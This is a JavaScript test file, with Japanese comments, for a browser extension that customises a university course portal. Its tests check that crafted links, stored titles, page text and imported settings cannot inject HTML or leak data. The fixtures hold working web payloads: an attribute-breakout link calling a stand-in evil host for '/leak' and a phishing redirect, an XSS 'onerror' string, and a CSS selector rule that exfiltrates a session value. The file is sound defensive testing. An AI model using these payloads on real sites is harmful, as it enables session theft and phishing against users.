import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { after, before, test } from "node:test";
import {
    EVIL,
    ROOM,
    closePage,
    launchBrowser,
    sendHtml,
    startServer,
    tempDir,
    wait
} from "./helpers/harness.mjs";

const evilHits = [];
let server;
let browser;

function handle(req, res, { host, url }) {
    if (host === EVIL) {
        evilHits.push(url.pathname + url.search);
        return sendHtml(res, "<title>evil</title>evil");
    }
    if (url.pathname === "/ct/course_1_news") {
        // 掲示板の投稿に紛れ込んだ細工済みリンクを想定
        return sendHtml(
            res,
            `<!doctype html><title>news</title><body>
<a id="bad" href='x"><img id=injected src="https://${EVIL}/leak"><meta http-equiv="refresh" content="1;url=https://${EVIL}/phish">'>参考資料</a>
<a id="course" href="/ct/course_777">元の科目名</a>`
        );
    }
    sendHtml(
        res,
        `<!doctype html><title>page</title><body><p id="secret-holder"><input type="hidden" name="SessionValue" value="abc123"></p>ok`
    );
}

const storedTitles = async () =>
    (await browser.worker.evaluate(
        async () => (await chrome.storage.sync.get("subjectTitles")).subjectTitles
    )) || {};
const syncGet = (keys) => browser.worker.evaluate((k) => chrome.storage.sync.get(k), keys);
const syncSet = (values) => browser.worker.evaluate((v) => chrome.storage.sync.set(v), values);
const optionsUrl = () => `chrome-extension://${browser.extensionId}/src/options/options.html`;

before(async () => {
    server = await startServer(handle);
    browser = await launchBrowser({ port: server.port });
});

after(async () => {
    await browser?.close();
    await server?.close();
});

test("科目名の編集モードでは、コースへのリンクだけを保存する", async () => {
    const page = await browser.context.newPage();
    await page.goto(`https://${ROOM}/ct/course_1_news`, { timeout: 15000 });
    await wait(800);
    let prompts = 0;
    page.on("dialog", (dialog) => {
        prompts++;
        dialog.accept(dialog.defaultValue() === "元の科目名" ? "新しい科目名" : dialog.defaultValue());
    });
    const [tab] = await browser.worker.evaluate(() =>
        chrome.tabs.query({ url: "https://room.chuo-u.ac.jp/ct/course_1_news" })
    );
    const enterEditMode = () =>
        browser.worker.evaluate(
            (id) => chrome.tabs.sendMessage(id, { action: "enterSelectionMode" }),
            tab.id
        );

    await enterEditMode();
    await page.click("#bad");
    await wait(800);
    assert.deepEqual(await storedTitles(), {});
    assert.equal(prompts, 0);

    await enterEditMode();
    await page.click("#course");
    await wait(1000);
    assert.deepEqual(await storedTitles(), { course_777: "新しい科目名" });
    assert.equal(await page.textContent("#course"), "新しい科目名");
    await closePage(page);
});

test("保存済みの科目名にHTMLが含まれていても、詳細設定では文字として表示する", async () => {
    await syncSet({
        subjectTitles: {
            [`x"><img id=injected src="https://${EVIL}/leak"><meta http-equiv="refresh" content="1;url=https://${EVIL}/phish">`]:
                "<b id=bold>val</b>"
        }
    });
    evilHits.length = 0;
    const page = await browser.context.newPage();
    await page.goto(optionsUrl());
    await wait(3000);
    assert.ok(page.url().startsWith("chrome-extension://"), "外部サイトへ移動しない");
    assert.deepEqual(evilHits, []);
    assert.equal(await page.locator("#injected, #bold").count(), 0);
    assert.ok((await page.textContent("#subjectTitlesList")).includes("<b id=bold>val</b>"));
    await closePage(page);
});

test("ページの文字列をHTMLとして実行せずに、誤答の語句を強調する", async () => {
    await syncSet({ subjectTitles: {} });
    const page = await browser.context.newPage();
    const dialogs = [];
    page.on("dialog", (dialog) => {
        dialogs.push(dialog.message());
        dialog.dismiss().catch(() => {});
    });
    await page.route(`https://${ROOM}/ct/xss`, (route) =>
        route.fulfill({
            contentType: "text/html; charset=utf-8",
            body: `<!doctype html><title>xss</title><body>
<p id="payload">&lt;img src=x onerror=alert('XSS')&gt; 次のうち誤りを選べ</p>
<p id="multi">誤りと間違いと誤り</p>`
        })
    );
    await page.goto(`https://${ROOM}/ct/xss`, { timeout: 15000 });
    await wait(2000);
    const result = await page.evaluate(() => ({
        payloadText: document.getElementById("payload").textContent,
        injected: document.querySelectorAll("#payload img").length,
        marks: [...document.querySelectorAll(".manaba-customizer-highlight")].map((m) => m.textContent)
    }));
    assert.deepEqual(dialogs, []);
    assert.equal(result.injected, 0);
    assert.ok(result.payloadText.includes("<img src=x onerror=alert('XSS')>"));
    assert.deepEqual(result.marks, ["誤り", "誤り", "間違い", "誤り"]);
    await closePage(page);
});

test("設定ファイルのインポートは内容を検証し、ページを書き換える設定は確認を求める", async () => {
    const dir = tempDir("import");
    const writeJson = (name, data) => {
        const file = path.join(dir, name);
        fs.writeFileSync(file, typeof data === "string" ? data : JSON.stringify(data));
        return file;
    };
    const importFile = async (file, accept) => {
        const page = await browser.context.newPage();
        const messages = [];
        page.on("dialog", (dialog) => {
            messages.push(dialog.message());
            accept ? dialog.accept() : dialog.dismiss();
        });
        await page.goto(optionsUrl());
        await wait(500);
        await page.setInputFiles("#importInput", file);
        await wait(1200);
        await closePage(page);
        return messages;
    };
    const evilFile = writeJson("evil.json", {
        customCss: `input[name="SessionValue"][value^="abc"] { background: url("https://${EVIL}/css-leak") }`,
        replacements: { ok: "提出期限は延長されました" },
        subjectTitles: { "x\"><img src=//evil.example/a>": "bad", course_9: "OK" },
        enabled: "true",
        unknown: 1
    });
    await syncSet({ customCss: "", replacements: {}, subjectTitles: {} });

    let messages = await importFile(evilFile, false);
    assert.equal(messages.length, 1);
    assert.ok(messages[0].includes("カスタムCSS") && messages[0].includes("置換ルール (1件)"));
    let stored = await syncGet(["customCss", "replacements", "subjectTitles"]);
    assert.equal(stored.customCss, "");
    assert.deepEqual(stored.replacements, {});

    evilHits.length = 0;
    const page = await browser.context.newPage();
    await page.goto(`https://${ROOM}/ct/home`, { timeout: 15000 });
    await wait(1500);
    assert.deepEqual(evilHits, [], "キャンセル後はページの情報を送信しない");
    assert.ok(!(await page.textContent("body")).includes("提出期限は延長"));
    await closePage(page);

    await importFile(evilFile, true);
    stored = await syncGet(["customCss", "replacements", "subjectTitles", "enabled", "unknown"]);
    assert.ok(stored.customCss.includes("css-leak"));
    assert.equal(stored.replacements.ok, "提出期限は延長されました");
    assert.deepEqual(stored.subjectTitles, { course_9: "OK" });
    assert.equal(stored.enabled, true);
    assert.equal(stored.unknown, undefined);

    await syncSet({ customCss: "", replacements: {}, subjectTitles: { course_5: "ゼミ" }, removeSaturday: false });
    const options = await browser.context.newPage();
    await options.goto(optionsUrl());
    await wait(500);
    const [download] = await Promise.all([
        options.waitForEvent("download"),
        options.click("#exportBtn")
    ]);
    const exported = path.join(dir, "exported.json");
    await download.saveAs(exported);
    await closePage(options);
    await syncSet({ subjectTitles: {}, removeSaturday: true });
    messages = await importFile(exported, true);
    stored = await syncGet(["subjectTitles", "removeSaturday"]);
    assert.deepEqual(messages, [], "自分でエクスポートした設定は確認なしで復元");
    assert.deepEqual(stored.subjectTitles, { course_5: "ゼミ" });
    assert.equal(stored.removeSaturday, false);

    messages = await importFile(writeJson("broken.json", "[1,2]"), true);
    assert.equal(messages.length, 1);
    assert.ok(messages[0].includes("読み込みに失敗"));
});
